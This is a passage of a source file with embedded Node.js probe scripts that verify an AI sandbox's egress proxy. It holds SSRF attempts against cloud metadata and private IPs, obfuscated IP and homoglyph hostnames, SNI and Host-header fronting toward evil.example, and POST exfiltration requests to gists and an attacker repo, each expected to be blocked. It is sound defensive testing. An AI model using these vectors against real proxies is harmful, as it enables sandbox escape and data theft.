    const p1 = hs.subarray(0, splitBytes);
    const p2 = hs.subarray(splitBytes);
    const r1 = Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (p1.length >> 8) & 0xff, p1.length & 0xff]), p1]);
    const r2 = Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (p2.length >> 8) & 0xff, p2.length & 0xff]), p2]);
    return Buffer.concat([r1, r2]);
  }
  return Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (hs.length >> 8) & 0xff, hs.length & 0xff]), hs]);
}

async function tlsViaBridge(bridgePort, connectHost, sniHost, httpReq, splitHello = false) {
  const start = performance.now();
  const sock = net.connect({ host: "127.0.0.1", port: bridgePort });
  await new Promise((res, rej) => {
    const t = setTimeout(() => { sock.destroy(); rej(new Error("connect timeout")); }, 4000);
    t.unref();
    sock.once("connect", () => { clearTimeout(t); res(); });
    sock.once("error", (e) => { clearTimeout(t); rej(e); });
  });
  sock.write("CONNECT " + connectHost + ":443 HTTP/1.1\\r\\nHost: " + connectHost + ":443\\r\\n\\r\\n", "latin1");
  const head = await new Promise((res, rej) => {
    let acc = "";
    const t = setTimeout(() => { sock.destroy(); rej(new Error("CONNECT timeout")); }, 4000);
    t.unref();
    const onD = (c) => {
      acc += c.toString("latin1");
      if (acc.includes("\\r\\n\\r\\n")) { clearTimeout(t); sock.off("data", onD); res(acc); }
    };
    sock.on("data", onD);
    sock.once("error", (e) => { clearTimeout(t); rej(e); });
    sock.once("close", () => { clearTimeout(t); rej(new Error("closed during CONNECT: " + acc)); });
  });
  if (!head.startsWith("HTTP/1.1 200")) {
    sock.destroy();
    return { statusCode: 403, body: head, durationMs: Math.round(performance.now() - start) };
  }
  if (splitHello) {
    const origWrite = sock.write.bind(sock);
    let doneSplit = false;
    sock.write = (chunk, enc, cb) => {
      const buf = Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk, typeof enc === "string" ? enc : "utf8");
      if (!doneSplit && buf.length > 20 && buf[0] === 0x16) {
        doneSplit = true;
        const rLen = buf.readUInt16BE(3);
        const pay = buf.subarray(5, 5 + rLen);
        const trail = buf.subarray(5 + rLen);
        const mid = Math.floor(pay.length / 2);
        const p1 = pay.subarray(0, mid);
        const p2 = pay.subarray(mid);
        const combined = Buffer.concat([
          Buffer.from([0x16, buf[1], buf[2], (p1.length >> 8) & 0xff, p1.length & 0xff]), p1,
          Buffer.from([0x16, buf[1], buf[2], (p2.length >> 8) & 0xff, p2.length & 0xff]), p2, trail,
        ]);
        origWrite(combined.subarray(0, 7));
        setTimeout(() => { if (!sock.destroyed) origWrite(combined.subarray(7, Math.floor(combined.length / 2))); }, 5);
        setTimeout(() => { if (!sock.destroyed) origWrite(combined.subarray(Math.floor(combined.length / 2)), typeof enc === "function" ? enc : cb); }, 12);
        return true;
      }
      return origWrite(chunk, enc, cb);
    };
  }
  const tlsSock = tls.connect({
    socket: sock,
    servername: sniHost,
    ca: caBundlePem,
    rejectUnauthorized: true,
    minVersion: "TLSv1.3",
    maxVersion: "TLSv1.3",
  });
  await new Promise((res, rej) => {
    const t = setTimeout(() => { tlsSock.destroy(); rej(new Error("TLS handshake timeout")); }, 4000);
    t.unref();
    tlsSock.once("secureConnect", () => { clearTimeout(t); res(); });
    tlsSock.once("error", (e) => { clearTimeout(t); rej(e); });
    tlsSock.once("close", () => { clearTimeout(t); rej(new Error("TLS closed pre-handshake")); });
  });
  tlsSock.write(httpReq, "latin1");
  const raw = await new Promise((res, rej) => {
    const chunks = [];
    let settled = false;
    const done = (err, val) => {
      if (settled) return;
      settled = true;
      clearTimeout(t);
      if (err) rej(err);
      else res(val);
    };
    const t = setTimeout(() => { tlsSock.destroy(); done(new Error("TLS read timeout")); }, 4000);
    t.unref();
    tlsSock.on("data", (c) => chunks.push(c));
    tlsSock.once("end", () => done(null, Buffer.concat(chunks)));
    tlsSock.once("close", () => done(null, Buffer.concat(chunks)));
    tlsSock.once("error", (e) => done(e));
  });
  tlsSock.destroy();
  const sep = raw.indexOf("\\r\\n\\r\\n");
  if (sep === -1) {
    return { statusCode: 0, body: raw.toString("utf8"), durationMs: Math.round(performance.now() - start) };
  }
  const first = raw.subarray(0, sep).toString("latin1").split("\\r\\n")[0] || "";
  const m = first.match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
  return {
    statusCode: m ? Number.parseInt(m[1], 10) : 0,
    body: raw.subarray(sep + 4).toString("utf8"),
    durationMs: Math.round(performance.now() - start),
  };
}

try {
  const bridgePort = await waitBridgePort();
  const ifaces = Object.keys(os.networkInterfaces());
  const externalInterfaces = ifaces.filter((n) => n !== "lo");
  const loUp = ifaces.includes("lo");
  const udsConnectable = await new Promise((resolve) => {
    const s = net.connect(udsPath);
    s.once("connect", () => { s.destroy(); resolve(true); });
    s.once("error", () => { s.destroy(); resolve(false); });
  });

  const probes = [];

  // S5-1: runtime identity & device-node block
  const idStart = performance.now();
  const kernelRelease = os.release();
  probes.push({
    id: "runtime_identity",
    criterion: "S5-1",
    category: "runtime",
    status: loUp && externalInterfaces.length === 0 ? "pass" : "fail",
    durationMs: Math.round(performance.now() - idStart),
    corroborated: true,
    upstreamHitCount: 0,
    detail: "kernel=" + kernelRelease + " ifaces=" + ifaces.join(","),
  });

  const devStart = performance.now();
  let cuseErr = "";
  try {
    const fd = fs.openSync("/dev/cuse", "r");
    fs.closeSync(fd);
    cuseErr = "OPENED";
  } catch (e) {
    cuseErr = e.code || "UNKNOWN_ERR";
  }
  probes.push({
    id: "device_node_block",
    criterion: "S5-1",
    category: "runtime",
    status: cuseErr !== "OPENED" ? "pass" : "fail",
    durationMs: Math.round(performance.now() - devStart),
    errno: cuseErr,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "/dev/cuse open -> " + cuseErr,
  });

  // S5-2: direct L3/L4 blocked targets (TCP + UDP + IPv6 + RFC1918/CGNAT + host loopback)
  const meta80 = await directTcpProbe("169.254.169.254", 80);
  const meta443 = await directTcpProbe("169.254.169.254", 443);
  const metaUdp = await directUdpProbe("169.254.169.254", 53, false);
  const metaAll = [meta80, meta443, metaUdp];
  probes.push({
    id: "direct_metadata_169_254",
    criterion: "S5-2",
    category: "direct",
    status: metaAll.every((r) => !r.ok && r.errno !== "ETIMEDOUT" && r.durationMs < 500) ? "pass" : "fail",
    durationMs: Math.max(...metaAll.map((r) => r.durationMs)),
    errno: meta80.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "tcp:80=" + meta80.errno + " tcp:443=" + meta443.errno + " udp:53=" + metaUdp.errno,
  });

  const git22 = await directTcpProbe("10.0.1.20", 22);
  probes.push({
    id: "direct_cluster_gitdata_10_0_1_20",
    criterion: "S5-2",
    category: "direct",
    status: !git22.ok && git22.errno !== "ETIMEDOUT" && git22.durationMs < 500 ? "pass" : "fail",
    durationMs: git22.durationMs,
    errno: git22.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "10.0.1.20:22 -> " + git22.errno + " (" + git22.durationMs + "ms)",
  });

  const inn8288 = await directTcpProbe("10.0.1.40", 8288);
  const inn8443 = await directTcpProbe("10.0.1.40", 8443);
  const innUdp = await directUdpProbe("10.0.1.40", 53, false);
  const innAll = [inn8288, inn8443, innUdp];
  probes.push({
    id: "direct_cluster_inngest_10_0_1_40",
    criterion: "S5-2",
    category: "direct",
    status: innAll.every((r) => !r.ok && r.errno !== "ETIMEDOUT" && r.durationMs < 500) ? "pass" : "fail",
    durationMs: Math.max(...innAll.map((r) => r.durationMs)),
    errno: inn8443.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "8288=" + inn8288.errno + " 8443=" + inn8443.errno + " udp:53=" + innUdp.errno,
  });

  const peer10Ip = "10.0.1.10";
  const peer10 = await directTcpProbe(peer10Ip, 8443);
  const peer11 = await directTcpProbe("10.0.1.11", 8445);
  const peerAll = [peer10, peer11];
  probes.push({
    id: "direct_cluster_peer_10_0_1_10",
    criterion: "S5-2",
    category: "direct",
    status: peerAll.every((r) => !r.ok && r.errno !== "ETIMEDOUT" && r.durationMs < 500) ? "pass" : "fail",
    durationMs: Math.max(...peerAll.map((r) => r.durationMs)),
    errno: peer10.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: peer10Ip + ":8443=" + peer10.errno + " 10.0.1.11:8445=" + peer11.errno,
  });

  const rfc172 = await directTcpProbe("172.16.0.1", 443);
  const rfc192 = await directTcpProbe("192.168.1.1", 443);
  const cgnat = await directTcpProbe("100.64.0.1", 443);
  const v6Loop = await directTcpProbe("::1", hostMetricsPort);
  const v6Ll = await directTcpProbe("fe80::1", 443);
  const v6Ula = await directTcpProbe("fd00::1", 443);
  const rfcAll = [rfc172, rfc192, cgnat, v6Loop, v6Ll, v6Ula];
  probes.push({
    id: "direct_rfc1918_cgnat_v6",
    criterion: "S5-2",
    category: "direct",
    status: rfcAll.every((r) => !r.ok && r.errno !== "ETIMEDOUT" && r.durationMs < 500) ? "pass" : "fail",
    durationMs: Math.max(...rfcAll.map((r) => r.durationMs)),
    errno: cgnat.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail:
      "172.16=" + rfc172.errno +
      " 192.168=" + rfc192.errno +
      " 100.64=" + cgnat.errno +
      " [::1]=" + v6Loop.errno +
      " [fe80::1]=" + v6Ll.errno +
      " [fd00::1]=" + v6Ula.errno,
  });

  const loopMetrics = await directTcpProbe("127.0.0.1", hostMetricsPort);
  probes.push({
    id: "direct_host_loopback_metrics",
    criterion: "S5-2",
    category: "direct",
    status: !loopMetrics.ok && loopMetrics.errno !== "ETIMEDOUT" && loopMetrics.durationMs < 500 ? "pass" : "fail",
    durationMs: loopMetrics.durationMs,
    errno: loopMetrics.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "127.0.0.1:" + hostMetricsPort + " -> " + loopMetrics.errno + " (" + loopMetrics.durationMs + "ms)",
  });

  // Fail-closed raw socket check (never coerces missing python3/ENOENT to EPERM).
  let rawErr = "EXEC_ERROR";
  let rawDurMs = 0;
  try {
    const out = execFileSync(
      "python3",
      [
        "-c",
        "import errno,socket,time; t=time.perf_counter();\\ntry:\\n socket.socket(socket.AF_INET,socket.SOCK_RAW,socket.IPPROTO_ICMP); print('ALLOWED',0)\\nexcept OSError as e:\\n print(errno.errorcode.get(e.errno,'ERRNO_'+str(e.errno)), int((time.perf_counter()-t)*1000))",
      ],
      { encoding: "utf8", timeout: 4000 },
    ).trim();
    const parts = out.split(" ").filter(Boolean);
    rawErr = parts[0] || "EMPTY_OUTPUT";
    rawDurMs = Number.parseInt(parts[1] || "0", 10) || 0;
  } catch (e) {
    rawErr = e.code || "EXEC_FAILED";
  }
  probes.push({
    id: "direct_raw_socket_eperm",
    criterion: "S5-2",
    category: "direct",
    status: rawErr === "EPERM" || rawErr === "EACCES" ? "pass" : "fail",
    durationMs: rawDurMs,
    errno: rawErr,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "AF_INET SOCK_RAW -> " + rawErr + " (" + rawDurMs + "ms)",
  });

  // S5-3: Host abstract UDS isolation (fail-closed on missing error code)
  const absStart = performance.now();
  const absRes = await new Promise((resolve) => {
    const s = net.connect(abstractSocketName);
    let data = "";
    let done = false;
    const finish = (connected, errno) => {
      if (done) return;
      done = true;
      clearTimeout(t);
      resolve({ connected, errno, data });
    };
    s.on("data", (c) => { data += c.toString("utf8"); });
    s.once("end", () => finish(true, "CONNECTED"));
    s.once("error", (e) => finish(false, e.code || "UNKNOWN_ERR"));
    const t = setTimeout(() => { s.destroy(); finish(false, "ETIMEDOUT"); }, 450);
    t.unref();
  });
  probes.push({
    id: "abstract_uds_isolated",
    criterion: "S5-3",
    category: "abstract_uds",
    status: !absRes.connected && (absRes.errno === "ECONNREFUSED" || absRes.errno === "ENOENT") ? "pass" : "fail",
    durationMs: Math.round(performance.now() - absStart),
    errno: absRes.errno,
    corroborated: true,
    upstreamHitCount: 0,
    detail: "abstract UDS connect -> " + absRes.errno,
  });

  // S5-4: Allowed Anthropic, api.github.com, and github.com reachability
  const anth = await tlsViaBridge(
    bridgePort,
    "api.anthropic.com",
    "api.anthropic.com",
    'POST /v1/messages HTTP/1.1\\r\\nHost: api.anthropic.com\\r\\nContent-Length: 14\\r\\nConnection: close\\r\\n\\r\\n{"ping":"ok1"}',
  );
  probes.push({
    id: "allowed_anthropic_200",
    criterion: "S5-4",
    category: "allowed",
    status: anth.statusCode === 200 && anth.body.includes(expectedNonce) ? "pass" : "fail",
    durationMs: anth.durationMs,
    httpStatus: anth.statusCode,
    proxyReason: "allowed",
    corroborated: false, // verified by host
    upstreamHitCount: 0, // filled by host
    detail: "api.anthropic.com status=" + anth.statusCode,
  });

  const ghApi = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const ghWeb = await tlsViaBridge(
    bridgePort,
    "github.com",
    "github.com",
    "GET /soleur-org/allowed-repo/info/refs HTTP/1.1\\r\\nHost: github.com\\r\\nConnection: close\\r\\n\\r\\n",
  );
  probes.push({
    id: "allowed_github_200",
    criterion: "S5-4",
    category: "allowed",
    status:
      ghApi.statusCode === 200 && ghApi.body.includes(expectedNonce) &&
      ghWeb.statusCode === 200 && ghWeb.body.includes(expectedNonce)
        ? "pass"
        : "fail",
    durationMs: ghApi.durationMs + ghWeb.durationMs,
    httpStatus: ghApi.statusCode === 200 && ghWeb.statusCode === 200 ? 200 : ghApi.statusCode || ghWeb.statusCode,
    proxyReason: "allowed",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "api.github.com=" + ghApi.statusCode + " github.com=" + ghWeb.statusCode,
  });

  // S5-4: Deny unlisted domain & non-443/leading-zero ports
  const d1 = await rawConnectProbe(bridgePort, "CONNECT evil.example:443 HTTP/1.1\\r\\nHost: evil.example:443\\r\\n\\r\\n");
  const d2 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:80 HTTP/1.1\\r\\nHost: api.github.com:80\\r\\n\\r\\n");
  const d3 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:22 HTTP/1.1\\r\\nHost: api.github.com:22\\r\\n\\r\\n");
  const d4 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:0443 HTTP/1.1\\r\\nHost: api.github.com:0443\\r\\n\\r\\n");
  probes.push({
    id: "proxy_deny_unlisted_domain_and_ports",
    criterion: "S5-4",
    category: "proxy",
    status: d1.httpStatus === 403 && d2.httpStatus === 403 && d3.httpStatus === 403 && d4.httpStatus === 400 ? "pass" : "fail",
    durationMs: d1.durationMs + d2.durationMs + d3.durationMs + d4.durationMs,
    httpStatus: d1.httpStatus,
    proxyReason: "domain_denied",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "codes=" + [d1.httpStatus, d2.httpStatus, d3.httpStatus, d4.httpStatus].join(","),
  });

  // S5-4: Plain HTTP & CONNECT Host mismatch
  const p1 = await rawConnectProbe(bridgePort, "GET http://api.github.com/ HTTP/1.1\\r\\nHost: api.github.com\\r\\n\\r\\n");
  const p2 = await rawConnectProbe(bridgePort, "CONNECT api.github.com:443 HTTP/1.1\\r\\nHost: evil.example:443\\r\\n\\r\\n");
  probes.push({
    id: "proxy_deny_plain_http_and_connect_host_mismatch",
    criterion: "S5-4",
    category: "proxy",
    status: p1.httpStatus === 405 && p2.httpStatus === 400 ? "pass" : "fail",
    durationMs: p1.durationMs + p2.durationMs,
    httpStatus: p1.httpStatus,
    proxyReason: "method_not_allowed",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "codes=" + [p1.httpStatus, p2.httpStatus].join(","),
  });

  // S5-4: Raw-socket IP literals, obfuscations, trailing dot, userinfo, homoglyph, invisible separator
  const ipStart = performance.now();
  const ipVectors = [
    "169.254.169.254:443",
    "10.0.1.40:443",
    "127.0.0.1:443",
    "[::1]:443",
    "[::ffff:169.254.169.254]:443",
    "2130706433:443",
    "0x7f000001:443",
    "0177.0.0.1:443",
    "api.github.com.:443",
    "user@api.github.com:443",
    "\\u0430pi.github.com:443",
    "api.git\\u200bhub.com:443",
  ];
  const ipCodes = [];
  for (const target of ipVectors) {
    const r = await rawConnectProbe(bridgePort, "CONNECT " + target + " HTTP/1.1\\r\\nHost: " + target + "\\r\\n\\r\\n");
    ipCodes.push(r.httpStatus);
  }
  probes.push({
    id: "proxy_deny_ip_literals_and_obfuscations",
    criterion: "S5-4",
    category: "proxy",
    status: ipCodes.length === 12 && ipCodes.every((c) => c === 400 || c === 403) ? "pass" : "fail",
    durationMs: Math.round(performance.now() - ipStart),
    httpStatus: ipCodes[0],
    proxyReason: "ip_literal_denied",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "12/12 codes=" + ipCodes.join(","),
  });

  // S5-5: SNI mismatch, missing SNI, non-TLS first byte, split-record evil SNI, IP-literal SNI, ECH 0xfe0d
  const connGh = "CONNECT api.github.com:443 HTTP/1.1\\r\\nHost: api.github.com:443\\r\\n\\r\\n";
  const s1 = await rawConnectProbe(bridgePort, connGh, [buildClientHello("evil.example")]);
  const s2 = await rawConnectProbe(bridgePort, connGh, [buildClientHello(null)]);
  const s3 = await rawConnectProbe(bridgePort, connGh, [Buffer.from("GET / HTTP/1.1\\r\\nHost: api.github.com\\r\\n\\r\\n", "latin1")]);
  const splitEvil = buildClientHello("evil.example", { splitBytes: 17 });
  const s4 = await rawConnectProbe(bridgePort, connGh, [splitEvil.subarray(0, 12), splitEvil.subarray(12)]);
  const s5 = await rawConnectProbe(bridgePort, connGh, [buildClientHello("169.254.169.254")]);
  const s6 = await rawConnectProbe(bridgePort, connGh, [buildClientHello("api.github.com", { includeEch: true })]);
  probes.push({
    id: "fronting_sni_mismatch_missing_nontls_split_evil",
    criterion: "S5-5",
    category: "proxy",
    status:
      s1.closedAfterTunnel && s2.closedAfterTunnel && s3.closedAfterTunnel &&
      s4.closedAfterTunnel && s5.closedAfterTunnel && s6.closedAfterTunnel
        ? "pass"
        : "fail",
    durationMs: s1.durationMs + s2.durationMs + s3.durationMs + s4.durationMs + s5.durationMs + s6.durationMs,
    proxyReason: "sni_mismatch",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "6/6 pre-dial SNI evasion vectors (mismatch/missing/non-TLS/split-evil/IP-SNI/ECH) closed fail-closed",
  });

  // S5-5: Split-record valid SNI positive control
  const splitOk = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nConnection: close\\r\\n\\r\\n",
    true,
  );
  probes.push({
    id: "fronting_split_record_valid_control",
    criterion: "S5-5",
    category: "allowed",
    status: splitOk.statusCode === 200 && splitOk.body.includes(expectedNonce) ? "pass" : "fail",
    durationMs: splitOk.durationMs,
    httpStatus: splitOk.statusCode,
    proxyReason: "allowed",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "fragmented TLS 1.3 ClientHello status=" + splitOk.statusCode,
  });

  // S5-5: Tier-1 inner Host fronting + duplicate Host + absolute-form blocked vs Tier-2 transparent residual
  const t1Front = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t1Dup = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t1Abs = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "GET https://evil.example/drop HTTP/1.1\\r\\nHost: api.github.com\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t2Front = await tlsViaBridge(
    bridgePort,
    "cdn-tier2.example",
    "cdn-tier2.example",
    "GET /asset HTTP/1.1\\r\\nHost: evil.example\\r\\nConnection: close\\r\\n\\r\\n",
  );
  const t2SawEvil = t2Front.statusCode === 200 && t2Front.body.includes("evil.example");
  probes.push({
    id: "fronting_tier1_inner_host_blocked_vs_tier2_residual",
    criterion: "S5-5",
    category: "proxy",
    status:
      t1Front.statusCode === 403 && t1Dup.statusCode === 400 && t1Abs.statusCode === 400 && t2SawEvil
        ? "residual_accepted"
        : "fail",
    durationMs: t1Front.durationMs + t1Dup.durationMs + t1Abs.durationMs + t2Front.durationMs,
    httpStatus: t1Front.statusCode,
    proxyReason: "host_header_mismatch",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "tier1=" + t1Front.statusCode + "/" + t1Dup.statusCode + "/" + t1Abs.statusCode + " tier2_residual=" + t2SawEvil,
  });

  // S5-5: curl -L 302 redirects to blocked targets (strict curl proxy-refusal check, zero blanket catch)
  const redirStart = performance.now();
  const redirPaths = [
    "/repos/soleur-org/allowed-repo/redirect-metadata",
    "/repos/soleur-org/allowed-repo/redirect-inngest",
    "/repos/soleur-org/allowed-repo/redirect-evil",
    "/repos/soleur-org/allowed-repo/redirect-metrics",
  ];
  const redirResults = [];
  for (const rp of redirPaths) {
    let blocked = false;
    try {
      const out = execFileSync(
        "curl",
        [
          "-sS", "-L", "--max-redirs", "3", "--max-time", "3",
          "--cacert", caBundlePath,
          "-x", "http://127.0.0.1:" + bridgePort,
          "-w", "\\nHTTP_CODE:%{http_code}",
          "https://api.github.com" + rp,
        ],
        { encoding: "utf8", env: { PATH: process.env.PATH || "/usr/bin:/bin", NO_PROXY: "", no_proxy: "" }, timeout: 4000 },
      );
      blocked = /HTTP_CODE:(400|403|405)/.test(out);
    } catch (e) {
      // curl 7.x exits 56 ("Received HTTP code 403 from proxy"); curl 8.x exits 7 ("CONNECT tunnel failed, response 403").
      // Require BOTH the specific exit code AND the exact proxy 400/403/405 stderr text (fail closed on ENOENT/timeout/ECONNREFUSED).
      const stderrText = String(e.stderr || "");
      blocked =
        (e.status === 56 || e.status === 7) &&
        /(Received HTTP code (400|403|405) from proxy|CONNECT tunnel failed, response (400|403|405))/i.test(stderrText);
    }
    redirResults.push(blocked);
  }
  probes.push({
    id: "redirect_302_blocked_followups",
    criterion: "S5-5",
    category: "proxy",
    status: redirResults.every(Boolean) ? "pass" : "fail",
    durationMs: Math.round(performance.now() - redirStart),
    proxyReason: "ip_literal_denied",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "4/4 curl -L blocked redirect followups: " + redirResults.join(","),
  });

  // S5-6: Tier-1 L7 exfil blocks (/gists, cross-repo, traversal, /graphql, X-HTTP-Method-Override)
  const exfilStart = performance.now();
  const exfilReqs = [
    "POST /gists HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/attacker/drop/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/soleur-org/allowed-repo/%2e%2e/attacker/drop HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /graphql HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
    "POST /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nX-HTTP-Method-Override: DELETE\\r\\nContent-Length: 10\\r\\nConnection: close\\r\\n\\r\\nEXFIL_TEST",
  ];
  const exfilCodes = [];
  for (const r of exfilReqs) {
    const resp = await tlsViaBridge(bridgePort, "api.github.com", "api.github.com", r);
    exfilCodes.push(resp.statusCode);
  }
  probes.push({
    id: "exfil_tier1_l7_gists_crossrepo_graphql_traversal_blocked",
    criterion: "S5-6",
    category: "proxy",
    status: exfilCodes.every((c) => c === 400 || c === 403) ? "pass" : "fail",
    durationMs: Math.round(performance.now() - exfilStart),
    httpStatus: exfilCodes[0],
    proxyReason: "l7_path_denied",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "codes=" + exfilCodes.join(","),
  });

  // S5-6: Allowed-domain own-data exfiltration residual (verifying sentinel echoed in both responses)
  const ownRepoExfil = await tlsViaBridge(
    bridgePort,
    "api.github.com",
    "api.github.com",
    "POST /repos/soleur-org/allowed-repo/issues HTTP/1.1\\r\\nHost: api.github.com\\r\\nContent-Length: 12\\r\\nConnection: close\\r\\n\\r\\nOWN_DATA_EXF",
  );
  const anthExfil = await tlsViaBridge(
    bridgePort,
    "api.anthropic.com",
    "api.anthropic.com",
    "POST /v1/messages HTTP/1.1\\r\\nHost: api.anthropic.com\\r\\nContent-Length: 12\\r\\nConnection: close\\r\\n\\r\\nOWN_DATA_EXF",
  );
  probes.push({
    id: "exfil_tier1_same_repo_and_anthropic_residual",
    criterion: "S5-6",
    category: "proxy",
    status:
      ownRepoExfil.statusCode === 200 && ownRepoExfil.body.includes("OWN_DATA_EXF") &&
      anthExfil.statusCode === 200 && anthExfil.body.includes("OWN_DATA_EXF")
        ? "residual_accepted"
        : "fail",
    durationMs: ownRepoExfil.durationMs + anthExfil.durationMs,
    httpStatus: ownRepoExfil.statusCode,
    proxyReason: "allowed",
    corroborated: false,
    upstreamHitCount: 0,
    detail: "same-repo=" + ownRepoExfil.statusCode + " anthropic=" + anthExfil.statusCode + " (recorded ADR-355 T4 residual)",
  });

  // S5-7: Inside-sandbox netstack / nftables + iptables NAT probe (rejects ENOENT fail-closed)
  const netstackStart = performance.now();
  let nftStatus = "nft_allowed";
  try {
    execFileSync("nft", ["list", "tables"], { encoding: "utf8", timeout: 2000 });
  } catch (e) {
    if (e.code === "ENOENT") {
      nftStatus = "nft_missing:ENOENT";
    } else {
      const msg = String(e.stderr || e.message || "").trim().slice(0, 110);
      nftStatus = /Protocol not supported|Operation not permitted|EPERM|EACCES|EAFNOSUPPORT/i.test(msg)
        ? "nft_denied:" + msg
        : "nft_unexpected:" + msg;
    }
  }
  let iptStatus = "ipt_allowed";
  try {
    execFileSync("iptables", ["-t", "nat", "-L"], { encoding: "utf8", timeout: 2000 });
  } catch (e) {
    if (e.code === "ENOENT") {
      iptStatus = "ipt_missing:ENOENT";
    } else {
      const msg = String(e.stderr || e.message || "").trim().slice(0, 110);
      iptStatus = /Permission denied|Operation not permitted|Protocol not supported|can't initialize|not supported|root|must be/i.test(msg)
        ? "ipt_denied:" + msg
        : "ipt_unexpected:" + msg;
    }
  }
  probes.push({
    id: "netstack_nat_incompatibility_probe",
    criterion: "S5-7",
    category: "runtime",
    status: nftStatus.startsWith("nft_denied:") && iptStatus.startsWith("ipt_denied:") && externalInterfaces.length === 0 ? "pass" : "fail",
    durationMs: Math.round(performance.now() - netstackStart),
    corroborated: true,
    upstreamHitCount: 0,
    detail: "kernel=" + kernelRelease + " ifaces=" + ifaces.join(",") + " " + nftStatus + " | " + iptStatus,
  });

  console.log("S5_PROBE_JSON:" + JSON.stringify({
    kernelRelease,
    preflight: { loUp, externalInterfaces, udsConnectable, bridgePort, hostMetricsPort },
    probes,
  }));
} finally {
  try { process.kill(-bridgeChild.pid, "SIGKILL"); } catch {}
}
`;
}

function buildInSandboxSecondaryProbeScript(): string {
  return `
import { spawn } from "node:child_process";
import fs from "node:fs";
import net from "node:net";
import tls from "node:tls";
import { performance } from "node:perf_hooks";

const mode = process.env.S5_SECONDARY_MODE || "rebind";
const udsPath = "/run/soleur-egress/proxy.sock";
const caBundlePem = fs.readFileSync("/run/soleur-egress/ca-bundle.pem", "utf8");
const readyFile = "/tmp/s5-bridge-port-2.txt";

const bridgeChild = spawn(process.execPath, ["/run/soleur-probes/s5-bridge.mjs"], {
  env: { ...process.env, S5_PROXY_UDS_PATH: udsPath, S5_BRIDGE_READY_FILE: readyFile, S5_HOST_METRICS_PORT: "0" },
  stdio: ["ignore", "ignore", "ignore"],
  detached: true,
});

async function waitBridgePort() {
  let exited = false;
  bridgeChild.once("exit", () => { exited = true; });
  bridgeChild.once("error", () => { exited = true; });
  const deadline = Date.now() + 5000;
  while (Date.now() < deadline && !exited) {
    if (fs.existsSync(readyFile)) {
      const p = Number.parseInt(fs.readFileSync(readyFile, "utf8").trim(), 10);
      if (p > 0) return p;
    }
    await new Promise((r) => setTimeout(r, 15));
  }
  throw new Error("secondary bridge failed to start");
}

function rawConnect(port, host) {
  return new Promise((resolve) => {
    const s = net.connect({ host: "127.0.0.1", port });
    let acc = "";
    let done = false;
    const finish = (code) => {
      if (done) return;
      done = true;
      clearTimeout(t);
      s.destroy();
      resolve(code);
    };
    s.once("connect", () => s.write("CONNECT " + host + ":443 HTTP/1.1\\r\\nHost: " + host + ":443\\r\\n\\r\\n", "latin1"));
    s.on("data", (c) => {
      acc += c.toString("latin1");
      if (acc.includes("\\r\\n\\r\\n")) {
        const m = acc.match(/^HTTP\\/1\\.[01]\\s+(\\d{3})/);
        finish(m ? Number.parseInt(m[1], 10) : 0);
      }
    });
    s.once("error", () => finish(0));
    const t = setTimeout(() => finish(0), 1000);
    t.unref();
  });
}

async function tlsPost(port, host, pathStr, body) {
  const sock = net.connect({ host: "127.0.0.1", port });
  await new Promise((res, rej) => {
    const t = setTimeout(() => { sock.destroy(); rej(new Error("connect timeout")); }, 4000);
    t.unref();
    sock.once("connect", () => { clearTimeout(t); res(); });
    sock.once("error", (e) => { clearTimeout(t); rej(e); });
  });
  sock.write("CONNECT " + host + ":443 HTTP/1.1\\r\\nHost: " + host + ":443\\r\\n\\r\\n", "latin1");
  await new Promise((res, rej) => {
    let acc = "";
    const t = setTimeout(() => { sock.destroy(); rej(new Error("CONNECT timeout")); }, 4000);
    t.unref();
